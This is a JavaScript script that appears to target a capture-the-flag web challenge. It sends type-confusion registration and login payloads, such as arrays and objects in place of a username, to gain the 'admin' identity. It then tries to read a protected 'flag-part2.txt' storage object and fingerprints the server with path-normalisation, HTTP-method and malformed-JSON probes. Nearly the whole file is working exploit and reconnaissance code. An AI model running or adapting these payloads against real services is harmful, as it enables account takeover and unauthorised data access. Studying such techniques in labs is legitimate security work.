import { req } from './cli.mjs';

const B = 'blog-assets-1250000000';
const P = `/cos/${B}/flag-part2.txt`;
const J = { 'Content-Type': 'application/json' };
const code = t => (t.match(/<Code>([^<]+)<\/Code>/) || [, t.replace(/\s+/g, ' ').slice(0, 40)])[1];
const sidOf = r => (r.headers['set-cookie'] || '').match(/sid=([0-9a-f]+)/)?.[1];

async function rq(path, opt) {
  for (let i = 0; i < 4; i++) {
    try { return await req(path, opt); } catch { await new Promise(r => setTimeout(r, 120)); }
  }
  return { status: 0, text: '(netfail)', headers: {} };
}
const raw = (path, body, opt = {}) => rq(path, { method: 'POST', headers: J, body, ...opt });

console.log('=== A. type-confusion on register: username as array/object/number ===');
const cases = [
  ['["admin"]', '{"username":["admin"],"password":"Passw0rd!"}'],
  ['["admin","x"]', '{"username":["admin","x"],"password":"Passw0rd!"}'],
  ['["a","d","m","i","n"]', '{"username":["a","d","m","i","n"],"password":"Passw0rd!"}'],
  ['{"0":"admin"}', '{"username":{"0":"admin"},"password":"Passw0rd!"}'],
  ['{"length":5,"0":"a"}', '{"username":{"length":5,"0":"admin"},"password":"Passw0rd!"}'],
  ['true', '{"username":true,"password":"Passw0rd!"}'],
  ['1', '{"username":1,"password":"Passw0rd!"}'],
  ['["ADMIN"]', '{"username":["ADMIN"],"password":"Passw0rd!"}'],
];
for (const [label, body] of cases) {
  const r = await raw('/api/register', body);
  const sid = sidOf(r);
  let m = '';
  if (sid) {
    const me = await rq('/api/me', { sid });
    const c = await rq(P, { sid });
    m = ` me=${me.text.replace(/\s+/g, '')} cos=${code(c.text)}`;
  }
  console.log(` ${String(r.status).padEnd(4)} ${label.padEnd(24)} ${r.text.slice(0, 52).padEnd(54)}${m}`);
}

console.log('\n=== B. login with array username (loose-eq vs strict-eq oracle) ===');
for (const [label, body] of [
  ['["admin"]', '{"username":["admin"],"password":"Passw0rd!"}'],
  ['["admin"] pw empty', '{"username":["admin"],"password":""}'],
  ['{"toString":..} shape', '{"username":{"user":"admin"},"password":"Passw0rd!"}'],
]) {
  const r = await raw('/api/login', body);
  const sid = sidOf(r);
  let m = '';
  if (sid) { m = ' me=' + (await rq('/api/me', { sid })).text.replace(/\s+/g, '') + ' cos=' + code((await rq(P, { sid })).text); }
  console.log(` ${String(r.status).padEnd(4)} ${label.padEnd(24)} ${r.text.slice(0, 50).padEnd(52)}${m}`);
}

console.log('\n=== C. stack fingerprint ===');
const fp = [];
fp.push(['GET /api/posts/ (trailing slash, no sid)', await rq('/api/posts/'), '']);
fp.push(['GET /API/posts (case)', await rq('/API/posts'), '']);
fp.push(['HEAD /api/me', await rq('/api/me', { method: 'HEAD' }), '']);
fp.push(['OPTIONS /api/me', await rq('/api/me', { method: 'OPTIONS' }), '']);
fp.push(['GET /api/me?x', await rq('/api/me?x=1'), '']);
fp.push(['GET /index.html', await rq('/index.html'), '']);
fp.push(['GET / (root)', await rq('/'), '']);
fp.push(['GET /api//me', await rq('/api//me'), '']);
fp.push(['GET /api/./me', await rq('/api/./me'), '']);
fp.push(['GET /api/%6de', await rq('/api/%6de'), '']);
fp.push(['JSON with trailing garbage', await raw('/api/login', '{"username":"a","password":"b"}xyz'), '']);
fp.push(['JSON empty body', await raw('/api/login', ''), '']);
fp.push(['JSON deep nest 200', await raw('/api/login', '{"username":{"a":{"b":{"c":1}}},"password":"x"}'), '']);
for (const [label, r, _] of fp) {
  const h = Object.keys(r.headers || {}).sort().join(',');
  console.log(` ${String(r.status).padEnd(4)} ${label.padEnd(36)} ct=${(r.headers['content-type'] || '-').slice(0, 32).padEnd(34)} hdrs=${h.slice(0, 90)}`);
  if (r.text && r.text.length < 120) console.log(`      body: ${r.text.replace(/\s+/g, ' ').slice(0, 110)}`);
}

console.log('\n=== D. response header set for /cos vs /api/me (verbose) ===');
const a = await rq(P); const b = await rq('/api/me'); const c = await rq('/');
for (const [n, r] of [['/cos 403', a], ['/api/me 401', b], ['/ 200', c]]) {
  console.log(` ${n}: ${JSON.stringify(r.headers)}`);
}
